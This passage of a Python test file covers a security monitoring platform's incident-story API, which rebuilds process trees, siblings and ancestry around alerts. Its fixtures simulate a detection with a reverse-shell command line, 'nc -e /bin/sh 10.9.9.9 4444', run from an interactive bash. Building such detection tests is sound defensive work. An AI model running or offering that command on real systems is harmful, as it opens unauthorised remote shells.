    _post(gw, org["device"], [ar.detection("st-legacy", 42, ts=now - 5)], batch_id=4)
    legacy = _alert_id(api, t, "st-legacy")
    refused = api.post(f"/api/alerts/{legacy}/incident-story/snapshot", headers=auth(t), json={"case_id": case})
    assert refused.status_code == 409 and refused.json()["error"]["code"] == "no_process_guid"
    closed = api.post(
        f"/api/cases/{case}/close", headers=auth(t), json={"classification": "confirmed", "resolution": "Validado"}
    )
    assert closed.status_code == 200, closed.text
    assert api.post(url, headers=auth(t), json={"case_id": case}).status_code == 409
    with session_scope() as db:
        actions = [a for (a,) in db.query(AuditEvent.action).filter(AuditEvent.tenant_id == org["tenant"])]
    assert actions.count("case.note") == 2 and "search.incident_story" in actions


def test_a_story_opened_on_another_process_of_the_alert_keeps_the_alerts_window(api, gw, org):
    _old_shell(gw, org)
    t, dev = org["analyst"], org["device"]["device_id"]
    alert_id = _alert_id(api, t, "st-long")
    # the analyst walks up to the parent from the alert: the window stays on the alert, the trigger on its process
    r = api.get(f"/api/devices/{dev}/incident-story", params={"guid": G_OLDP, "alert_id": alert_id}, headers=auth(t))
    assert r.status_code == 200, r.text
    s = r.json()
    assert s["root"] == G_OLDP and s["window"]["anchor"] == "alert" and s["before_window"] is True
    # bash was started before the window too: the window shows no child of sshd, and says where the trigger is not
    assert [n["guid"] for n in s["nodes"]] == [f"{BOOT}:1:1", G_OLDP]  # init, known by sshd's parent guid
    assert s["trigger"]["node"] is None and s["trigger"]["reason"] == "process_not_in_story"
    wide = api.get(
        f"/api/devices/{dev}/incident-story",
        params={"guid": G_OLDP, "alert_id": alert_id, "window_h": 12},
        headers=auth(t),
    ).json()
    assert [n["guid"] for n in wide["nodes"]] == [f"{BOOT}:1:1", G_OLDP, G_LONG] and wide["trigger"]["node"] == G_LONG
    assert [d["trigger"] for d in _by_guid(wide)[G_LONG]["detections"]["items"]] == [False, False, True]
    # only the path in the narrow window, and why: sshd's exec is in the lake, so the feed is on
    assert s["tree"] == {"has_more_than_path": False, "off_path": 0, "reason": "no_other_processes"}


# ----------------------------------------------------------------------------- the siblings and the full tree

G_LS, G_VIM, G_VIM_SH = f"{BOOT}:310:960", f"{BOOT}:320:970", f"{BOOT}:330:980"


def _siblings_scene(gw, org):
    """nc (the detection's process) started nothing; its parent bash also ran ls and vim, and vim started a shell."""
    now = int(time.time())
    _post(
        gw,
        org["device"],
        [
            ar.process(200, 100, "/usr/bin/bash", "bash -i", now - 60, guid=G_BASH, parent_guid=G_SSHD),
            ar.process(300, 200, "/usr/bin/nc", "nc -e /bin/sh 10.9.9.9 4444", now - 50, guid=G_NC, parent_guid=G_BASH),
            ar.process(310, 200, "/usr/bin/ls", "ls -la /tmp", now - 48, guid=G_LS, parent_guid=G_BASH),
            ar.process(320, 200, "/usr/bin/vim", "vim notes", now - 47, guid=G_VIM, parent_guid=G_BASH),
            ar.process(330, 320, "/bin/sh", "sh -c make", now - 46, guid=G_VIM_SH, parent_guid=G_VIM),
            _nc_detection("st-sib", now - 45),
        ],
    )  # fmt: skip
    return now


def _spy_clickhouse(monkeypatch):
    seen: list[str] = []
    real = incident_story.clickhouse.tenant_query

    def spy(tenant_id, sql, params=None, *args, **kwargs):
        seen.append(sql)
        return real(tenant_id, sql, params, *args, **kwargs)

    monkeypatch.setattr(incident_story.clickhouse, "tenant_query", spy)
    return seen


def test_the_other_children_of_the_ancestors_are_siblings_one_level_deep_in_one_query(api, gw, org, monkeypatch):
    _siblings_scene(gw, org)
    t = org["analyst"]
    alert_id = _alert_id(api, t, "st-sib")
    queries = _spy_clickhouse(monkeypatch)
    s = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    # one aggregated query for the children of every ancestor (bash and sshd), one to count what the siblings started
    sibling_queries = [q for q in queries if "OVER (PARTITION BY parent_guid)" in q]
    assert len(sibling_queries) == 1
    assert len([q for q in queries if "uniqExact(process_guid)" in q]) == 1

    assert [n["guid"] for n in s["nodes"]] == ["inferred:1", G_SSHD, G_BASH, G_NC, G_LS, G_VIM]
    nodes = _by_guid(s)
    assert [(nodes[g]["relation"], nodes[g]["level"], nodes[g]["parent_guid"]) for g in (G_LS, G_VIM)] == [
        ("sibling", 0, G_BASH),
        ("sibling", 0, G_BASH),
    ]
    # one level: vim's shell is counted, never walked; nc (the root) started nothing
    assert G_VIM_SH not in nodes
    assert {g: nodes[g]["children_total"] for g in nodes} == {
        "inferred:1": None,
        G_SSHD: 1,
        G_BASH: 3,
        G_NC: 0,
        G_LS: 0,
        G_VIM: 1,
    }
    vim = nodes[G_VIM]
    assert (vim["path"], vim["cmdline"], vim["pid"], vim["ppid"], vim["source"]) == (
        "/usr/bin/vim",
        "vim notes",
        320,
        200,
        "telemetry",
    )
    assert vim["start"] is not None and vim["event_id"] and "files" in vim and "prevalence" in vim
    assert s["truncated"]["siblings"] is False
    assert s["siblings"] == {"shown": 2, "omitted": 0, "per_parent": 25, "max": 150}
    assert s["tree"] == {"has_more_than_path": True, "off_path": 2, "reason": None}

    # the caps: per ancestor (oldest first) and the node budget, with what was left out counted
    monkeypatch.setattr(incident_story, "SIBLINGS_PER_PARENT", 1)
    one = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    assert [n["guid"] for n in one["nodes"]] == ["inferred:1", G_SSHD, G_BASH, G_NC, G_LS]
    assert one["truncated"]["siblings"] is True and one["siblings"]["omitted"] == 1
    monkeypatch.setattr(incident_story, "SIBLINGS_PER_PARENT", 25)
    few = api.get(f"/api/alerts/{alert_id}/incident-story", params={"nodes": 5}, headers=auth(t)).json()
    assert [n["guid"] for n in few["nodes"]] == ["inferred:1", G_SSHD, G_BASH, G_NC, G_LS]
    assert few["truncated"]["siblings"] is True and few["siblings"] == {**s["siblings"], "shown": 1, "omitted": 1}
    assert _by_guid(few)[G_BASH]["children_total"] == 3  # counted all the same
    monkeypatch.setattr(incident_story, "SIBLINGS_MAX", 0)
    none = api.get(f"/api/alerts/{alert_id}/incident-story", headers=auth(t)).json()
    assert [n["guid"] for n in none["nodes"]] == ["inferred:1", G_SSHD, G_BASH, G_NC]
    assert none["siblings"]["omitted"] == 2 and none["truncated"]["siblings"] is True
    # the tree only holds the path now, and says the bounds are why (never "no other process")
    assert none["tree"] == {"has_more_than_path": False, "off_path": 0, "reason": "limits"}


def test_the_story_says_why_the_full_tree_is_only_the_path(api, gw, org):
    """No process off the chain to the detection: the story says why, from what it found and from its coverage."""
    now = int(time.time())
    t = org["analyst"]

    def story_of(device, external_id, extra=()):
        _post(gw, device, [*extra, _nc_detection(external_id, now - 45)], batch_id=11)
        return api.get(f"/api/alerts/{_alert_id(api, t, external_id)}/incident-story", headers=auth(t)).json()

    # a host that never sent a process row: only the alert's lineage knows the chain
    off = story_of(enroll(gw, make_enrollment_token(org["tenant"]), hostname="no-proc"), "st-off")
    assert [n["source"] for n in off["nodes"]] == ["inferred", "lineage", "lineage", "lineage"]
    assert off["tree"] == {"has_more_than_path": False, "off_path": 0, "reason": "process_telemetry_off"}
    # process rows that name no process: nothing can be tied to its parent
    legacy = story_of(
        enroll(gw, make_enrollment_token(org["tenant"]), hostname="no-guid"),
        "st-noguid",
        [ar.process(300, 200, "/usr/bin/nc", "nc", now - 50), ar.process(200, 100, "/usr/bin/bash", "bash", now - 60)],
    )
    assert legacy["tree"]["reason"] == "guid_missing"
    # the process feed is on, but the process of the detection is only in the lineage
    lineage = story_of(
        enroll(gw, make_enrollment_token(org["tenant"]), hostname="lineage-only"),
        "st-lineage",
        [ar.process(900, 1, "/usr/sbin/cron", "cron", now - 30, guid=f"{BOOT}:900:1", parent_guid=f"{BOOT}:1:1")],
    )
    assert lineage["nodes"][-1]["guid"] == G_NC and lineage["nodes"][-1]["source"] == "lineage"
    assert lineage["tree"]["reason"] == "root_from_lineage"
    # an unknown process: an empty story that still says why
    empty = api.get(
        f"/api/devices/{org['device']['device_id']}/incident-story", params={"guid": f"{BOOT}:9:9"}, headers=auth(t)
    ).json()
    assert empty["tree"] == {"has_more_than_path": False, "off_path": 0, "reason": "process_telemetry_off"}
    assert empty["truncated"]["siblings"] is False and empty["siblings"]["shown"] == 0


def test_detection_item_keeps_the_whole_command_line() -> None:
    # The agent cuts a command line at 1,024 characters with its own "…"; the story never cuts it again (the old
    # 1 KiB default dropped the tail and the agent's mark with it).
    cmdline = "python3 -c '" + "A" * 3000 + "'"
    item = incident_story._detection_item(
        {"eid": "e1", "observed_at": None, "cmdline": cmdline, "exe": "/usr/bin/" + "p" * 2000}, "guid"
    )
    assert item["cmdline"] == cmdline
    assert item["exe"] == "/usr/bin/" + "p" * 2000


# ------------------------------------------------------------------------------ the way up to the root of the host

# Windows guids: win:<pid>:<CreateTime> (FILETIME). 133801632000000000 = 2025-01-01T00:00:00Z.
_FT = 133_801_632_000_000_000
W_SVC, W_SVCHOST, W_CMD, W_PS = (
    f"win:{p}:{_FT + i * 10_000_000}" for p, i in ((780, 0), (880, 60), (5100, 120), (5200, 125))
)


def _win_process(pid, parent, path, cmdline, ts, guid, parent_guid, action="start"):
    row = ar.process(pid, parent, path, cmdline, ts, guid=guid, parent_guid=parent_guid)
    row["columns"]["action"] = action
    return row


def test_a_windows_parent_older_than_the_telemetry_is_known_by_its_guid(api, gw, org):
    """svchost started at boot, before the agent: no exec of it, no lineage. Its guid still names it (pid and creation
    time), a file row it made gives its image, and the story says the chain stops above it and why."""
    now = int(time.time())
    host = enroll(gw, make_enrollment_token(org["tenant"]), hostname="win-1")
    svchost_file = ar.file(880, "C:\\Windows\\System32\\svchost.exe", "write", "C:\\Windows\\Temp\\x.log", now - 70)
    svchost_file["columns"]["process_guid"] = W_SVCHOST
    _post(
        gw,
        host,
        [
            _win_process(5100, 880, "C:\\Windows\\System32\\cmd.exe", "cmd /c whoami", now - 60, W_CMD, W_SVCHOST),
            _win_process(5200, 5100, "C:\\Windows\\System32\\whoami.exe", "whoami", now - 59, W_PS, W_CMD),
            svchost_file,
        ],
    )
    t = org["analyst"]
    s = api.get(f"/api/devices/{host['device_id']}/incident-story", params={"guid": W_PS}, headers=auth(t)).json()
    assert [n["guid"] for n in s["nodes"]] == [W_SVCHOST, W_CMD, W_PS]
    svchost = _by_guid(s)[W_SVCHOST]
    assert (svchost["source"], svchost["pid"], svchost["path"]) == ("guid", 880, "C:\\Windows\\System32\\svchost.exe")
    assert svchost["start"] == "2025-01-01T00:01:00Z"  # the creation time the guid carries
    assert _by_guid(s)[W_CMD]["link_to_parent"] == "guid"
    assert s["ancestry"] == {
        "complete": False,
        "stop": "parent_before_telemetry",
        "missing_pid": 880,
        "links": {"guid": 2},
    }

    # with services.exe in the telemetry (an agent that sends its process snapshot), the chain reaches the root
    _post(
        gw,
        host,
        [
            _win_process(780, 640, "C:\\Windows\\System32\\services.exe", "", now - 80, W_SVC, ""),
            _win_process(880, 780, "C:\\Windows\\System32\\svchost.exe", "svchost -k netsvcs", now - 75, W_SVCHOST,
                         W_SVC),
        ],
        batch_id=2,
    )  # fmt: skip
    full = api.get(f"/api/devices/{host['device_id']}/incident-story", params={"guid": W_PS}, headers=auth(t)).json()
    assert [n["guid"] for n in full["nodes"]] == [W_SVC, W_SVCHOST, W_CMD, W_PS]
    assert full["ancestry"]["complete"] is True and full["ancestry"]["stop"] == "root"


def test_without_a_parent_guid_the_parent_pid_is_stitched_inside_its_window_and_says_so(api, gw, org):
    """A process whose parent guid is empty (a Windows parent whose pid was in doubt, an older agent): the newest exec
    of its parent pid before it, inside PPID_WINDOW, tied weakly (``ppid``); an exit of that pid in between means the
    pid was free when the child started, and nothing is stitched."""
    now = int(time.time())
    host = enroll(gw, make_enrollment_token(org["tenant"]), hostname="win-2")
    g_parent, g_child, g_old, g_orphan = (f"win:{p}:{_FT + i}" for p, i in ((900, 1), (901, 2), (950, 3), (951, 4)))
    _post(
        gw,
        host,
        [
            _win_process(900, 4, "C:\\Windows\\System32\\smss.exe", "", now - 600, g_parent, ""),
            _win_process(901, 900, "C:\\tools\\agent.exe", "agent", now - 60, g_child, ""),
            # pid 950 ran, exited, and only then was named as a parent: it is not this child's parent
            _win_process(950, 4, "C:\\old.exe", "", now - 500, g_old, ""),
            _win_process(950, 4, "C:\\old.exe", "", now - 400, g_old, "", action="exit"),
            _win_process(951, 950, "C:\\tools\\orphan.exe", "orphan", now - 50, g_orphan, ""),
        ],
    )
    t = org["analyst"]
    s = api.get(f"/api/devices/{host['device_id']}/incident-story", params={"guid": g_child}, headers=auth(t)).json()
    assert [n["guid"] for n in s["nodes"]] == [g_parent, g_child]
    assert _by_guid(s)[g_child]["link_to_parent"] == "ppid"
    assert s["ancestry"] == {"complete": True, "stop": "root", "missing_pid": None, "links": {"ppid": 1}}

    orphan = api.get(f"/api/devices/{host['device_id']}/incident-story", params={"guid": g_orphan}, headers=auth(t))
    o = orphan.json()
    assert [n["guid"] for n in o["nodes"]] == [g_orphan]
    assert o["ancestry"] == {"complete": False, "stop": "parent_unknown", "missing_pid": 950, "links": {}}


def test_lineage_nodes_without_a_guid_still_climb_and_the_lookups_are_bounded(api, gw, org, monkeypatch):
    """The alert's lineage has an ancestor the agent could not give a guid (its start was not read): it is still the
    next step (``lineage``), and its parent pid 1 is init. A guid-only parent is looked up in other rows at most
    IDENTITY_LOOKUPS times per story."""
    now = int(time.time())
    host = enroll(gw, make_enrollment_token(org["tenant"]), hostname="no-guid-ancestor")
    g_x = f"{BOOT}:7000:900"
    row = ar.detection("st-lin-noguid", 7000, exe="/tmp/x", ts=now - 30)
    row["columns"].update(
        ppid="6000",
        process_guid=g_x,
        lineage=json.dumps(
            [
                {"guid": g_x, "pid": 7000, "ppid": 6000, "exe": "/tmp/x"},
                {"pid": 6000, "ppid": 1, "exe": "/usr/sbin/cron"},
            ]
        ),
        context_source="engine",
    )
    _post(gw, host, [row])
    t = org["analyst"]
    s = api.get(f"/api/alerts/{_alert_id(api, t, 'st-lin-noguid')}/incident-story", headers=auth(t)).json()
    assert [n["guid"] for n in s["nodes"]] == ["inferred:1", "lineage:1:6000", g_x]
    nodes = _by_guid(s)
    assert nodes[g_x]["link_to_parent"] == "lineage" and nodes["lineage:1:6000"]["path"] == "/usr/sbin/cron"
    assert s["ancestry"]["complete"] is True and s["ancestry"]["links"] == {"lineage": 1, "inferred": 1}

    # a guid-only parent with the lookups spent: still drawn (pid from the guid), never looked up
    monkeypatch.setattr(incident_story, "IDENTITY_LOOKUPS", 0)
    queries = _spy_clickhouse(monkeypatch)
    g_y, g_daemon = f"{BOOT}:7100:950", f"{BOOT}:999:5"
    _post(gw, host, [ar.process(7100, 999, "/usr/bin/y", "y", now - 20, guid=g_y, parent_guid=g_daemon)], batch_id=2)
    y = api.get(f"/api/devices/{host['device_id']}/incident-story", params={"guid": g_y}, headers=auth(t)).json()
    assert [n["guid"] for n in y["nodes"]] == [g_daemon, g_y]
    assert (_by_guid(y)[g_daemon]["source"], _by_guid(y)[g_daemon]["path"]) == ("guid", "")
    assert y["ancestry"]["stop"] == "parent_before_telemetry" and y["ancestry"]["missing_pid"] == 999
    assert not [q for q in queries if "'lineage' AS kind" in q]


def test_the_guid_carries_the_pid_and_the_windows_creation_time():
    assert incident_story._guid_parts(W_SVC) == (780, _FT)
    assert incident_story._guid_parts("bad") == (0, 0)
    assert incident_story._guid_start(W_SVC).isoformat() == "2025-01-01T00:00:00+00:00"
    assert incident_story._guid_start(f"{BOOT}:1:1") is None  # Linux ticks: the boot time is not known here
    assert incident_story._guid_start("win:4:0") is None
